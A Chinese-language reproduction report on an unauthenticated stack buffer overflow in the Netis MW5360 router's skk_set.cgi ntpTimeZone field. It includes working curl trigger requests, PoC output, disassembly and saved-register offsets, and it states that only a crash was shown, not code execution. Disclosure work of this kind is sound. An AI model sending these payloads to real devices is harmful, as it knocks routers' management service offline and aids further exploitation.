# VULN-mw5360-41-stkof-settbl-ntptimezone —— Netis MW5360 V1.0.1.7563 skk_set.cgi time_set/ntpTimeZone type16 Base64decode 栈缓冲溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→
  `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 →
  `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）第 53 项 `time_set`（0x43b6c4）
  → `setTblList` 0x41653c → `loop_setTbl` 0x41552c（table = `mib_table` 0x43d5d8，
  record = `pMib`，即 `*(u32*)0x43b8e0`）的 type 16 分支 0x416020
- 类型：**未认证栈缓冲溢出**（CWE-121 / CWE-787）——`loop_setTbl` 的 type 16 分支把 form 值
  `ntpTimeZone`（base64 文本）交给 `Base64decode($fp+0x40, value)`，**调用没有长度参数**；
  解码结果超过帧里那个 0x100 字节栈缓冲（memset 于 0x415550）就直接写穿栈帧：解码 404 字节时
  写到 `$fp+0x1d4` 的已保存 `$ra`（0x194 字节越过缓冲起点）
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&
  ntpTimeZone=base64('A'*404)&CountryStr=RU&ntpServIp=1.1.1.1`
  （`time_set` 在 `CGI_SET_FUNC_MAP` 命中后走 `setTblList`→`loop_setTbl`；
  `ntpTimeZone` 是 type 16 字段，见 §5.3）
- 与同固件其他条目的区别：
  - **不是 VULN-mw5360-23**（`urlFilterList` / `comment`，type 16 同一分支）：VULN-23 的
    PoC 用解码 ≤240 字节的输入，**0x100 栈缓冲没有越界**（报告原话「244 字节 < 0x100」），
    越界发生在随后的 `strcpy(pMib+offset, $fp+0x40)` 写进 32 字节 `comment` MIB 字段那一侧，
    解码 175..250 字节就靠 MIB 越界（破坏堆）崩。本条相反：**MIB 字段越界本身不崩**——
    `ntpTimeZone` 字段只有 8 字节，解码 396 字节（越界 388 字节）仍然 `["SUCCESS"]`；
    崩的是 **Base64decode 自己把 0x100 栈缓冲写穿**：控制实验里解码 404 字节且首字节为 0x00
    （`strcpy` 只见空串、完全不写 MIB）照样崩并留下 segv_handler 行（§5.4）。
  - 也不是 **CVE-2026-152159**（`loop_setTbl` 的 IP 地址分支 0x415f8c，type 6，把 form 值
    `strcpy` 进 0x100 栈缓冲），不是 VULN-mw5360-24（getter 侧 `loop_getTbl` 的 Base64encode
    栈溢出），也不是 VULN-mw5360-30/22/38 等其它函数。
- 可观察现象（对照 → 触发）：
  - 对照：`ntpTimeZone` 解码 5 字节（`UTC+8`）→ HTTP 200 `["SUCCESS"]`，boa.log 无 segv
  - 对照：解码 **256 字节**（正好填满 0x100 缓冲，NUL 落在 `$fp+0x100`）→ `["SUCCESS"]`，无 segv
  - 对照：解码 **396 字节**（超出 0x100 缓冲 140 字节，停在 `$fp+0x1cb`，差 1 字节碰到
    `$fp+0x1cc` 的已保存 `$s0`；同时把 8 字节 MIB 字段越界写 388 字节）→ `["SUCCESS"]`，无 segv
  - 触发：解码 **404 字节**（NUL 落到 `$fp+0x1d4` 已保存 `$ra`，前 4 字节把已保存 `$fp` 写成
    `0x41414141`）→ HTTP 200 且 **body 为空**（CGI 在打印状态字之前就崩死），
    `/var/log/boa.log` 新增 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`
    （二进制自带 segv_handler 0x407190 捕获 SIGSEGV）
  - 崩后：下一条 `skk_set.cgi` 请求 → `["LOCK"]`（死掉的 CGI 留下的全局锁）
  - 崩后：`skk_get.cgi?...routerState` 返回的 JSON 里 `pingWdogEnable` = `"65"`（0x41 = 'A'）、
    `pingWdogIp` = 73 个 `'A'`（0x133b..0x1383）——证明 `strcpy` 的落点是 `pMib+0x11f0`
    （即 `ntpTimeZone` 描述符的 offset），404 字节写到 0x1383，覆盖 0x133b 起的 `pingWdogIp`
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-41-stkof-settbl-ntptimezone.pcap` —— **132 帧**真实抓包，55124 字节，
    sha256 `25382cc8d0f6f7556cc141bbdee2e8e18b21ce68416683a3479c45c33bde34fe`
  - `poc/vuln-mw5360-41-stkof-settbl-ntptimezone.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发、单次稳定崩掉 CGI 子进程；已保存 `$ra` 被写到）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计「稳定崩溃」的 A:H。0x100 缓冲被写穿且已保存 `$ra` 被覆盖说明存在
控制流破坏的进一步潜力，但未证可控执行（§7），故不按 C/I 计分也不声称 RCE。）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler` 0x407900
  的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- 必须在**全新容器（出厂默认态）**上跑：一次崩溃会留下全局锁文件，之后所有 `skk_set`
  返回 `["LOCK"]`；本 PoC 的顺序把 3 个对照放在触发之前一次跑完。
- 触发所需字段：`mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&
  ntpTimeZone=<base64>&CountryStr=RU&ntpServIp=1.1.1.1`（与 web UI
  `var/web/js/time_setting_new.js` 的 `setData` 同字段）。`time_set` 是 `CGI_SET_FUNC_MAP`
  的键名（`get_form_value(params, "time_set")`），`app=sys_time` 对 `skk_set` 不影响分派。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 body 是否为空和 boa.log 里的
  segv_handler 行。
- 实测边界（另起全新容器逐长度探，不属本次抓包运行；`ntpTimeZone=base64('A'*N)`）：

| 解码长度 N | POST 响应 | 崩溃形态 |
|---|---|---|
| ≤ 396（逐点 5 / 8 / 16 / 100 / 255 / 256 / 257 / 300 / 350 / 380 / 390 / 396） | `["SUCCESS"]` | 不崩；仅栈帧 padding / MIB 字段被写坏 |
| 397 / 398 / 399 | `["SUCCESS"]` | 不崩 |
| 400 | 200 空 body | `qemu: uncaught target signal 11`（无 segv_handler 行），之后 `["LOCK"]` |
| 401 / 402 | 200 空 body | segv_handler 行 |
| 403 | 200 空 body | `qemu: uncaught target signal 11`（无 segv_handler 行） |
| 404 | 200 空 body | segv_handler 行 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 420 | 200 空 body | segv_handler 行 |

  - 阈值解释（loop_setTbl 帧 0x1d8，`$fp` = `sp`）：
    `$fp+0x40..0x13f` = memset 0x100 缓冲；`$fp+0x140..0x1cb` = 帧内 padding（无活局部变量）；
    `$fp+0x1cc` = 已保存 `$s0`（解码下标 396）；`$fp+0x1d0` = 已保存 `$fp`（下标 400）；
    `$fp+0x1d4` = 已保存 `$ra`（下标 404）。`Base64decode` 写 N 个解码字节 + 1 个 NUL，
    所以下标 400 先落在已保存 `$fp` 的最低字节、下标 404 落在 `$ra`。
  - **0x100 缓冲边界（N=257）本身没有可观察的崩溃阈值**：257..396 只写进栈帧 padding，
    表现仍是 `["SUCCESS"]`；第一次崩在 N=400（已保存 `$fp`），N=404 起命中 `$ra`。
  - 另一组控制（另起容器）：解码 **404 字节但首字节为 0x00**（`strcpy` 只拷空串，MIB 一个字节
    都不写）→ 200 空 body + segv_handler 行；崩后 routerState 里 `pingWdogEnable` 仍为 `"0"`、
    `pingWdogIp` 为 `""`（无 'A'）。说明崩溃来自 `Base64decode` 的栈写，不是 MIB 的 strcpy。
- 只测了 `time_set` 路径的 `ntpTimeZone` 字段；同一 mib_table 的其它 type 16 字段
  （`ddnsDomainName` 128、`ddnsUsername` 32、`ddnsPassword` 32，§5.3）走同一个 0x416020 分支，
  未单独出 PoC。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_v41_8 <镜像>`（只发布 80/tcp；
  本轮 `0.0.0.0:56569->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_v41_8 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名）
- 抓包：宿主机 `lo0`，filter `tcp port 56569`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_v41_8 "$IMG"
PORT=$(docker port mw5360_v41_8 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 一体化抓包 + 严格验证（本次 pcap 就是这样抓到的）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-41-stkof-settbl-ntptimezone.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-41-stkof-settbl-ntptimezone \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 3) 回写 MANIFEST（换新容器，沿用已抓到 PCAP 的 nonce）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-41-stkof-settbl-ntptimezone.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-41-stkof-settbl-ntptimezone \
    --nonce RV-ba794917796bff33dacd7092 --update-manifest
```

手工最小复现（curl）：

```bash
OK=$(python3 -c "import base64;print(base64.b64encode(b'UTC+8').decode())")
T=$(python3 -c "import base64;print(base64.b64encode(b'A'*404).decode())")
# 对照（应 ["SUCCESS"]）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&ntpTimeZone=$OK&CountryStr=RU&ntpServIp=1.1.1.1"
# 触发（HTTP 200 空 body）
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&time_set=1&app=sys_time&wl_link=0&ntpEnabled=1&ntpTimeZone=$T&CountryStr=RU&ntpServIp=1.1.1.1"
docker exec mw5360_v41_8 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-41-stkof-settbl-ntptimezone.pcap`；帧数 **132**；55124 字节；
  sha256 `25382cc8d0f6f7556cc141bbdee2e8e18b21ce68416683a3479c45c33bde34fe`
- nonce：`RV-ba794917796bff33dacd7092`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现 **8**
  次 = 本次 8 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（file / sha256 / 132 / lo0 / `tcp port 56569`）
- 逐流摘要（`tshark -r ... -d tcp.port==56569,http -Y http`）：

| frame | 流 | 内容 |
|---|---|---|
| 5 / 25 | 0 | `GET /cgi-bin/skk_get.cgi?...routerState` → 200（未登录 `login_flag=0`） |
| 34 / 39 | 1 | `POST /cgi-bin/skk_set.cgi`（对照 1，`ntpTimeZone`=base64("UTC+8")）→ 200 `["SUCCESS"]` |
| 49 / 53 | 2 | `POST /cgi-bin/skk_set.cgi`（对照 2，解码 256 字节）→ 200 `["SUCCESS"]` |
| 62 / 67 | 3 | `POST /cgi-bin/skk_set.cgi`（对照 3，解码 396 字节）→ 200 `["SUCCESS"]` |
| 75 / 95 | 4 | `GET ...routerState` → 200（对照后读回，`pingWdogIp` = 65 个 'A'） |
| 104 / 108 | 5 | `POST /cgi-bin/skk_set.cgi`（**触发**，解码 404 字节）→ 200，body **为空** |
| 118 / 123 | 6 | `POST /cgi-bin/skk_set.cgi`（崩后）→ 200 `["LOCK"]` |
| 131 | 7 | `GET ...routerState`（崩后读回；其响应 200 与最后一条 `GET /login.html` 落在抓包窗口之后，见下方说明） |

- 抓包窗口在 frame 131 那条 GET 请求的 ACK（frame 132）处结束：`repro-verify.sh` 在 PoC 退出后
  立即停 dumpcap，最后一条 GET 的响应与 `login.html` 请求没进 pcap；它们在 PoC 的运行输出里
  被验证过（§5.2）。验证器判 PASS 所需的 nonce 绑定（8 次）与触发请求（frame 104）都在 pcap 内。

### 5.2 关键响应 / 日志

PoC 在验证运行中的输出（`repro-verify.sh --capture-port` 的运行，同一 PoC、同一 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: ntpTimeZone=base64('UTC+8') -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: 5-byte ntpTimeZone adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: ntpTimeZone=base64('A'*256) (decoded == 0x100 buffer, NUL at $fp+0x100) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: 256 decoded bytes adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: ntpTimeZone=base64('A'*396) (decoded 396: 140 bytes past the 0x100 buffer, stops before saved $s0) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: 396 decoded bytes adds no segv_handler to boa.log: segv_count 0->0
[PASS] control: MIB overrun visible in skk_get (pingWdogIp == 'A'*65 after 396 decoded bytes at 0x11f0): HTTP 200 pingWdogIp_len=65
[PASS] trigger: ntpTimeZone=base64('A'*404) (decoded 404 -> saved $ra at $fp+0x1d4) does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] post-crash: skk_get shows pingWdogEnable='65' and pingWdogIp='A'*73 (404-byte strcpy at pMib+0x11f0 reaches 0x133b..0x1383): HTTP 200 pingWdogEnable=65 pingWdogIp_len=73
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 ntpTimeZone=base64('A'*404) ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
boa 仍在服务 `/login.html`（200）。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0（20 字节表项）；
  `time_set` 表项在 0x43b6c4：name "time_set"、f1 0x4148f4 `time_set`、f2 0x41493c `time_call`、
  f3 0x4409d0 `ex_timeset`；`loop_set` 在 0x419594 `jal setTblList`。
- `setTblList` 0x41653c：`get_form_value(params,"wl_idx")`（0x416560）为空 → 跳过 wlan 表；
  0x4165f0..0x416618 调用 `loop_setTbl(params, entry, 0x43d5d8 /* mib_table */,
  *(u32*)0x43b8e0 /* pMib */)`。
- `loop_setTbl` 0x41552c 帧 0x1d8：
  - 0x415550–0x415564：`memset($fp+0x40, 0, 0x100)`
  - 0x4155a0：`skk_get_http_value(params, entry, desc)`（desc+4 是内联字段名，
    走 `get_form_value` 取同名 form 值，0x41543c..0x415504）
  - 0x44 字节表项：name@+4、type@+0x2c、offset@+0x30、size@+0x38、stride@+0x3a、sub@+0x3c
  - 0x4155d8 `sltiu t8,type,0x12` → 0x415e44 跳表 0x427ac8；**下标 16 → 0x416020**
- type 16 分支（0x416020..0x416068，无任何长度检查）：

```
00416020  addiu $t8, $fp, 0x40
00416024  move  a0, t8
00416028  lw    a1, 0x34($fp)     ; form 值（base64 文本）
0041602c  jal   Base64decode      ; PLT 0x42a370 —— 只有 2 个参数（dst, src）
00416034..00416054  descriptor.offset @0x30 -> pMib + offset
00416058  addiu $t8, $fp, 0x40
0041605c  move  a0, v0
00416060  move  a1, t8
00416064  jal   strcpy            ; decoded -> pMib + offset（无长度检查）
```

- `ntpTimeZone` 的 MIB 描述符（libapmib.so 的 0x44 字节描述符表，记录位于文件偏移 0x3a958，
  名称内联在 +4）：**type = 16、offset = 0x11f0、size = 8、stride = 1**。
  邻接字段（同一张表，按 offset 排序，用于解释崩后 JSON）：
  `ntpEnabled` 0x11ef size 1 type 0；`ntpTimeZone` 0x11f0 size 8 type 16；
  `ntpServIp` 0x11f8 size 128 type 2；`ddnsEnabled` 0x1278；`ddnsType` 0x1279；
  `ddnsDomainName` 0x127a size 128 type 16；`ddnsUsername` 0x12fa size 32 type 16；
  `ddnsPassword` 0x131a size 32 type 16；`pingWdogEnable` 0x133a；`pingWdogIp` 0x133b size 128。
  运行时偏移被实测确认：404 字节从 0x11f0 写到 0x1383 → `pingWdogIp`（0x133b 起）
  正好 0x1383-0x133b+1 = **73** 个 'A'（PoC check 9），396 字节时是 65 个（check 5）。
- `Base64decode` 在 `libapmib.so`（vaddr 0x193fc）：按 table 扫到非法字符为长度，逐 4 字符写
  3 字节，最后 `sb zero,($a0)` 补 NUL；它写出的长度就是解码长度 + 1，没有上限。
- `loop_setTbl` 的帧布局（已保存寄存器在 0x415530..0x415538 写入）：
  `$ra` 0x1d4($sp)、`$fp` 0x1d0($sp)、`$s0` 0x1cc($sp)；`$fp` 在 0x41553c 赋为 `$sp`，
  所以 `$fp+0x40` 缓冲起点到 `$ra` 的距离 = 0x1d4-0x40 = **0x194 = 404**。

### 5.4 对照/边界的第一手观测（旁路探针，不属本次抓包）

- 逐长度表见 §2；关键的三点：
  - 解码 256 字节（0x100 整）→ `["SUCCESS"]`，无 segv：0x100 缓冲正好填满，NUL 落在 `$fp+0x100`
  - 解码 396 字节 → `["SUCCESS"]`，无 segv：超出缓冲 140 字节但只碰 padding，MIB 已越界 388 字节
  - 解码 400 字节起崩；404 字节时 NUL 落到 `$ra`
- 「首字节为 0x00 的解码 404 字节」实验（另起容器，`ntpTimeZone=base64(0x00 + 'A'*403)`）：
  200 空 body + segv_handler 行 + 之后 `["LOCK"]`；崩后 routerState 的 `pingWdogEnable` = `"0"`、
  `pingWdogIp` = `""`（没有任何 'A'）→ MIB 未被写，崩溃只可能来自 `Base64decode` 的栈写。
- 崩后 `skk_get.cgi?...routerState` 响应从 18880 字节涨到 19480 字节（被写坏的字段串变长）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `ntpTimeZone`=base64("UTC+8")（解码 5 字节） | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 对照 2 | 解码 256 字节 | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 对照 3 | 解码 396 字节（越 MIB 字段 388 字节） | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0；`pingWdogIp`=65 个 'A' |
| 触发 | 解码 404 字节 | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| MIB 写入落点 | `skk_get ... routerState` | `pingWdogEnable`=65、`pingWdogIp`='A'*73 | `65` / 73 个 'A' |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩后状态翻转
+ MIB 落点与描述符 offset 一致」→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：解码 404 字节时已保存 `$ra` 被 NUL 覆盖最低字节（且前 4 字节把 `$fp`
  写成 0x41414141），只到「崩掉 CGI」；没有构造出对齐、可跳转的目标，也没试其它长度/字节
  去争夺 `$ra` 完全控制，故 CVSS 只按 A:H 记 7.5。
- **0x100 边界本身无崩溃阈值**：解码 257..396 字节写穿 0x100 缓冲但不崩（落进帧 padding），
  首次崩在 400；报告如实写「阈值 400 / $ra 命中 404」，没有把 256 说成崩溃点。
- **崩溃形态随长度抖动**：400 / 403 是 `qemu: uncaught target signal 11`（无 segv_handler
  行），401/402/404/420 才有 segv_handler 行；两种都算该栈写造成的崩溃表现，PoC 取 404 跑有日志
  的那种。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求。
- **未穷举字段**：只做了 `time_set` 路径的 `ntpTimeZone`；`ddnsDomainName`/`ddnsUsername`/
  `ddnsPassword` 等同样走 0x416020 的 type 16 字段走别的 handler，未单独验证可达路径。
- **抓包窗口截尾**：pcap 在崩后那条 `GET ...routerState` 请求（frame 131）处结束，其响应与
  最后一条 `GET /login.html` 未进 pcap（PoC 输出里有 200 与 JSON）。触发请求、nonce 与
  segv 前后两次 LOCK 状态都在 pcap 内。
- **MIB 描述符表来源**：`ntpTimeZone` 的 0x44 字节记录静态取自 `libapmib.so` 的描述符表，
  没有在运行时从 `netis.cgi` 的 `mib_table` 0x43d5d8 直接读表；offset 0x11f0 与 size 8 由
  `pingWdogIp` 的 65/73 字节读数与边界行为交叉验证。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- `libapmib.so`：`Base64decode` 0x193fc、`Base64encode` 0x195b8；MIB 描述符记录
  （`ntpTimeZone` @ 文件偏移 0x3a958：type 16 / offset 0x11f0 / size 8）
- web UI：`var/web/js/time_setting_new.js`（`time_set` 请求的字段集）
- 同固件其他交付：`REPORT-VULN-mw5360-23-oobw-urlfilter-comment.md`（同一 type 16 分支，
  但越界发生在 `strcpy` 到 32 字节 MIB `comment` 字段，解码 ≤0x100）、
  `REPORT-CVE-2026-152159.md`（`loop_setTbl` 的 IP 分支栈缓冲溢出）、
  `REPORT-VULN-mw5360-24-stkof-loopgettbl-domainname.md`（getter 侧 Base64encode 栈溢出）
